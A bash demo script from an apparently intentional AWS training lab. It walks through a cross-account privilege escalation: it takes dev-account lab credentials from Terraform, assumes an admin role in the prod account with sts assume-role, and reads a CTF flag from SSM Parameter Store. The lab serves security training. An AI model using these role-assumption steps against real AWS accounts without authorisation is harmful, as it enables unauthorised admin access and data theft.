#!/bin/bash

# Demo script for cross-account simple-role-assumption privilege escalation
# This scenario demonstrates cross-account role assumption from dev to prod for admin access


# Disable AWS CLI paging
export AWS_PAGER=""

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Dim color for command display
DIM='\033[2m'
CYAN='\033[0;36m'

# Track attack commands for summary
ATTACK_COMMANDS=()

# Display a command before executing it
show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

# Display AND record an attack command
show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

# Configuration
STARTING_USER_DEV="pl-dev-xsare-to-admin-starting-user"
TARGET_ROLE_PROD="pl-prod-xsare-to-admin-target-role"

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}Cross-Account Simple Role Assumption Privilege Escalation Demo${NC}"
echo -e "${GREEN}========================================${NC}\n"

# Step 1: Retrieve credentials and region from Terraform grouped outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd ../../../../../../..  # Navigate to root of terraform project

# Get the module output using the grouped output pattern
MODULE_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.cross_account_dev_to_prod_one_hop_simple_role_assumption.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you've deployed this scenario with: terraform apply"
    exit 1
fi

# Extract credentials from the grouped output
STARTING_ACCESS_KEY_ID=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_access_key_id')
STARTING_SECRET_ACCESS_KEY=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_secret_access_key')
TARGET_ROLE_ARN=$(echo "$MODULE_OUTPUT" | jq -r '.target_role_arn')

if [ "$STARTING_ACCESS_KEY_ID" == "null" ] || [ -z "$STARTING_ACCESS_KEY_ID" ]; then
    echo -e "${RED}Error: Could not extract credentials from terraform output${NC}"
    exit 1
fi

if [ "$TARGET_ROLE_ARN" == "null" ] || [ -z "$TARGET_ROLE_ARN" ]; then
    echo -e "${RED}Error: Could not extract target role ARN from terraform output${NC}"
    exit 1
fi

# Extract readonly credentials for observation/polling steps
READONLY_ACCESS_KEY=$(terraform output -raw dev_readonly_user_access_key_id 2>/dev/null)
READONLY_SECRET_KEY=$(terraform output -raw dev_readonly_user_secret_access_key 2>/dev/null)

if [ -z "$READONLY_ACCESS_KEY" ] || [ "$READONLY_ACCESS_KEY" == "null" ]; then
    echo -e "${RED}Error: Could not find readonly credentials in terraform output${NC}"
    exit 1
fi

# Get region
AWS_REGION=$(terraform output -raw aws_region 2>/dev/null || echo "")

if [ -z "$AWS_REGION" ]; then
    echo -e "${YELLOW}Warning: Could not retrieve region from Terraform, defaulting to us-east-1${NC}"
    AWS_REGION="us-east-1"
fi

echo "Retrieved access key for: $STARTING_USER_DEV"
echo "Access Key ID: ${STARTING_ACCESS_KEY_ID:0:10}..."
echo "ReadOnly Key ID: ${READONLY_ACCESS_KEY:0:10}..."
echo "Target Role ARN: $TARGET_ROLE_ARN"
echo "Region: $AWS_REGION"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

# Navigate back to scenario directory
cd - > /dev/null

# Credential switching helpers
use_starting_creds() {
    export AWS_ACCESS_KEY_ID="$STARTING_ACCESS_KEY_ID"
    export AWS_SECRET_ACCESS_KEY="$STARTING_SECRET_ACCESS_KEY"
    unset AWS_SESSION_TOKEN
}
use_readonly_creds() {
    export AWS_ACCESS_KEY_ID="$READONLY_ACCESS_KEY"
    export AWS_SECRET_ACCESS_KEY="$READONLY_SECRET_KEY"
    unset AWS_SESSION_TOKEN
}

# Source demo permissions library for validation restriction
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
source "$SCRIPT_DIR/../../../../../../../scripts/lib/demo_permissions.sh"

# Restrict helpful permissions during validation run
restrict_helpful_permissions "$SCRIPT_DIR/scenario.yaml"
setup_demo_restriction_trap "$SCRIPT_DIR/scenario.yaml"

# [EXPLOIT] Step 2: Verify starting user identity in dev account
echo -e "${YELLOW}Step 2: Configuring AWS CLI with starting user credentials (dev account)${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

echo "Using region: $AWS_REGION"

show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
CURRENT_USER=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "Current identity: $CURRENT_USER"

if [[ ! $CURRENT_USER == *"$STARTING_USER_DEV"* ]]; then
    echo -e "${RED}Error: Not running as $STARTING_USER_DEV${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Verified starting user identity in dev account${NC}\n"

# [OBSERVATION] Step 3: Identify dev and prod accounts
echo -e "${YELLOW}Step 3: Identifying accounts${NC}"
use_readonly_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
show_cmd "ReadOnly" "aws sts get-caller-identity --query 'Account' --output text"
DEV_ACCOUNT_ID=$(aws sts get-caller-identity --query 'Account' --output text)
echo "Dev Account ID: $DEV_ACCOUNT_ID"

PROD_ACCOUNT_ID=$(echo $TARGET_ROLE_ARN | cut -d':' -f5)
echo "Prod Account ID: $PROD_ACCOUNT_ID"
echo -e "${GREEN}✓ Extracted account IDs${NC}\n"

# [EXPLOIT] Step 4: Confirm starting principal cannot read the SSM flag
# Negative test: the starting principal has no ssm:GetParameter. This replaces
# the old iam list-users check, which no longer fails once the
# situational-awareness recon baseline (iam:ListUsers) is attached.
echo -e "${YELLOW}Step 4: Confirming starting principal cannot read SSM flag (expect AccessDenied)${NC}"
FLAG_PARAM_NAME="/pathfinding-labs/flags/dev-to-prod-simple-role-assumption-to-admin"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
show_cmd "Attacker" "aws ssm get-parameter --name $FLAG_PARAM_NAME --region $AWS_REGION"
PROVE_CANT_OUTPUT=$(aws ssm get-parameter --name "$FLAG_PARAM_NAME" --region "$AWS_REGION" 2>&1 || true)
echo "$PROVE_CANT_OUTPUT"
if echo "$PROVE_CANT_OUTPUT" | grep -q "AccessDenied\|is not authorized"; then
    echo -e "${GREEN}✓ Confirmed: Cannot read the CTF flag without escalating (as expected)${NC}"
else
    echo -e "${RED}ERROR: Starting principal read the SSM flag without escalating.${NC}"
    echo -e "${RED}Remove ssm:GetParameter from the starting principal's Terraform IAM policy.${NC}"
    exit 1
fi
echo ""

# [EXPLOIT] Step 5: Assume the prod target role
echo -e "${YELLOW}Step 5: Assuming the target role in prod account${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
echo "Target Role ARN: $TARGET_ROLE_ARN"

show_attack_cmd "Attacker" "aws sts assume-role --role-arn $TARGET_ROLE_ARN --role-session-name cross-account-demo-session --query 'Credentials' --output json"
CREDENTIALS=$(aws sts assume-role \
    --role-arn $TARGET_ROLE_ARN \
    --role-session-name cross-account-demo-session \
    --query 'Credentials' \
    --output json)

export AWS_ACCESS_KEY_ID=$(echo $CREDENTIALS | jq -r '.AccessKeyId')
export AWS_SECRET_ACCESS_KEY=$(echo $CREDENTIALS | jq -r '.SecretAccessKey')
export AWS_SESSION_TOKEN=$(echo $CREDENTIALS | jq -r '.SessionToken')
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

# [OBSERVATION] Verify we assumed the role
show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
ROLE_IDENTITY=$(aws sts get-caller-identity --query 'Arn' --output text)
show_cmd "Attacker" "aws sts get-caller-identity --query 'Account' --output text"
CURRENT_ACCOUNT_ID=$(aws sts get-caller-identity --query 'Account' --output text)
echo "Current identity: $ROLE_IDENTITY"
echo "Current Account ID: $CURRENT_ACCOUNT_ID"

if [[ ! $ROLE_IDENTITY == *"$TARGET_ROLE_PROD"* ]]; then
    echo -e "${RED}Error: Failed to assume target role${NC}"
    exit 1
fi

if [ "$CURRENT_ACCOUNT_ID" != "$PROD_ACCOUNT_ID" ]; then
    echo -e "${RED}Error: Not in prod account after role assumption${NC}"
    exit 1
fi

echo -e "${GREEN}✓ Successfully assumed role in prod account${NC}\n"

# [OBSERVATION] Step 6: Escalation is proven by the CTF flag capture step
echo -e "${YELLOW}Step 6: Escalation to administrator access is proven by the CTF flag capture step${NC}"
echo ""

# [EXPLOIT] Step 7: Capture the CTF flag from SSM Parameter Store
echo -e "${YELLOW}Step 7: Capturing the CTF flag${NC}"
# Still operating with prod admin role credentials from the assume-role step
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
echo "Reading flag from SSM Parameter Store in prod account..."

show_attack_cmd "Attacker" "aws ssm get-parameter --name /pathfinding-labs/flags/dev-to-prod-simple-role-assumption-to-admin --query 'Parameter.Value' --output text"
FLAG_VALUE=$(aws ssm get-parameter \
    --name /pathfinding-labs/flags/dev-to-prod-simple-role-assumption-to-admin \
    --query 'Parameter.Value' \
    --output text)

if [ -z "$FLAG_VALUE" ] || [ "$FLAG_VALUE" == "None" ]; then
    echo -e "${RED}✗ Failed to read CTF flag from SSM${NC}"
    exit 1
fi

echo -e "${GREEN}✓ FLAG CAPTURED: $FLAG_VALUE${NC}\n"

# Restore helpful permissions for manual exploration
restore_helpful_permissions "$SCRIPT_DIR/scenario.yaml"

# Final summary
echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}PRIVILEGE ESCALATION SUCCESSFUL!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. Started as: $STARTING_USER_DEV in dev account ($DEV_ACCOUNT_ID)"
echo "2. Assumed role: $TARGET_ROLE_PROD in prod account ($PROD_ACCOUNT_ID)"
echo "3. Achieved: Administrative access in prod account"
echo "4. Captured: CTF flag from SSM Parameter Store"

echo -e "\n${YELLOW}Cross-Account Attack Path:${NC}"
echo "dev:$STARTING_USER_DEV → (sts:AssumeRole) → prod:$TARGET_ROLE_PROD → admin access"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

echo -e "\n${YELLOW}Attack Artifacts:${NC}"
echo "- No persistent artifacts created"
echo "- Role assumption created temporary session credentials that will expire"

echo -e "\n${BLUE}i This demonstrates a cross-account privilege escalation path${NC}"
echo -e "${BLUE}An attacker with dev account credentials can gain admin access to prod${NC}"

echo -e "\n${YELLOW}To clean up (no cleanup needed for this scenario):${NC}"
echo "  run plabs cleanup or use the plabs TUI/CLI"
echo ""

# Mark demo as active for plabs tracking
touch "$(dirname "$0")/.demo_active"
